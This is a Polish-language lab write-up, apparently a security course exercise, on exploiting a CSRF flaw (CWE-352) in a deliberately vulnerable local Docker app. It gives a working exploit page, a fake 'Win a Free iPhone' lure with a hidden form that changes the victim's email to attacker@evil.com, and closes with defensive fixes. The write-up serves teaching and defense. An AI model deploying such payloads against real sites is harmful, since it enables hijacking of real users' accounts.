# Zadanie 6.1 — CSRF na `POST /change-email` (CWE-352)

> **Cel:** zbudować działający exploit CSRF, który zmienia email zalogowanego
> użytkownika, zmuszając jego przeglądarkę do wysłania żądania na
> `http://127.0.0.1:6001/change-email` — bez znajomości hasła, wyłącznie dzięki
> aktywnej sesji ofiary.

| | |
|---|---|
| **Aplikacja** | `docker.io/mazurkatarzyna/csrf-ex1` → `http://127.0.0.1:6001` |
| **Logowanie** | `admin` / `admin123` |
| **Endpoint** | `POST /change-email`, parametr `new_email` |
| **Błąd** | brak tokenu CSRF; autoryzacja tylko cookie `session`; cookie bez `SameSite` |

## a) Uruchomienie
```bash
sudo docker run -dp 6001:6001 --name csrfex1 docker.io/mazurkatarzyna/csrf-ex1:latest
```

## b–e) Rozpoznanie
Mapa aplikacji (przez curl / Burp HTTP history):
- `GET /` → redirect `302 /login`
- `POST /login` (`username`, `password`) → `302 /dashboard`, ustawia
  `Set-Cookie: session=...; HttpOnly; Path=/` — **brak `SameSite`**
- `/dashboard`: `Current email: admin@example.com` + formularz
  `POST /change-email` z polem `new_email`

Przechwycony w Burpie **normalny** `POST /change-email`:
```
POST /change-email HTTP/1.1
Host: 127.0.0.1:6001
Content-Type: application/x-www-form-urlencoded
Cookie: ...; session=eyJ1c2VybmFtZSI6ImFkbWluIn0....
new_email=admintest%40example.com
```
**Kluczowa obserwacja:** żądanie autoryzuje się **wyłącznie cookie `session`**.
Nigdzie nie ma tokenu CSRF (ani w ciele, ani w nagłówku) → serwer nie odróżni
żądania z własnego formularza od żądania wywołanego przez obcą stronę.

## f–g) Exploit — [`exploit.html`](exploit.html)
Strona „Win a Free iPhone" z ukrytym formularzem POST:
```html
<form id="malicious" action="http://127.0.0.1:6001/change-email" method="POST" style="display:none;">
  <input type="hidden" name="new_email" value="attacker@evil.com">
</form>
<button onclick="document.getElementById('malicious').submit();">CLAIM YOUR PRIZE NOW!</button>
```
(wariant w pełni automatyczny: `<script>document.getElementById('malicious').submit()</script>`)

## h) Test — atak udany
1. Zalogowany jako `admin` (email `admin@example.com`).
2. Otwarcie `file:///.../6.1/exploit.html` w tej samej przeglądarce → klik „CLAIM…".
3. Serwer odpowiada: **„Email updated to attacker@evil.com!"**
4. `/dashboard` potwierdza: **Current email: attacker@evil.com**.

![Odpowiedź serwera: Email updated to attacker@evil.com](screeny/01_email_updated.png)
![Dashboard: Current email attacker@evil.com](screeny/02_dashboard_zmieniony.png)

Przeglądarka dołączyła cookie `session` do cross-site POST, a serwer — nie
mając tokenu CSRF — wykonał zmianę. Atak nie wymagał hasła ofiary.

> **Uwaga o `SameSite`:** nowoczesne przeglądarki domyślnie stosują
> `SameSite=Lax`, co blokuje cookie przy cross-site POST. Atak działa, bo cookie
> `session` nie ma ustawionego `SameSite` (w Firefoksie z wyłączonym
> `laxByDefault` leci bez przeszkód). Pewny dowód braku ochrony serwerowej:
> w Burp Repeater powtórzyć `POST /change-email` **bez `Origin`/`Referer`**,
> z samym cookie — zmiana i tak przechodzi.

## Na czym polega błąd (CWE-352)
Akcja zmieniająca stan (zmiana emaila) jest chroniona **tylko ciasteczkiem
sesji**, które przeglądarka dołącza automatycznie do każdego żądania na dany
host — także wywołanego przez stronę atakującego. Brak **tokenu CSRF** oznacza,
że serwer nie potrafi potwierdzić, że żądanie pochodzi z jego własnego UI.

## Jak naprawić
- **Token CSRF** (synchronizer token): losowy, per-sesja, w ukrytym polu
  formularza, weryfikowany po stronie serwera przy każdym POST/PUT/DELETE.
- **`SameSite=Lax`/`Strict`** na cookie sesji (blokuje wysyłkę cross-site).
- Weryfikacja nagłówków `Origin`/`Referer` dla żądań zmieniających stan.
- Dla wrażliwych operacji: ponowne uwierzytelnienie / potwierdzenie.
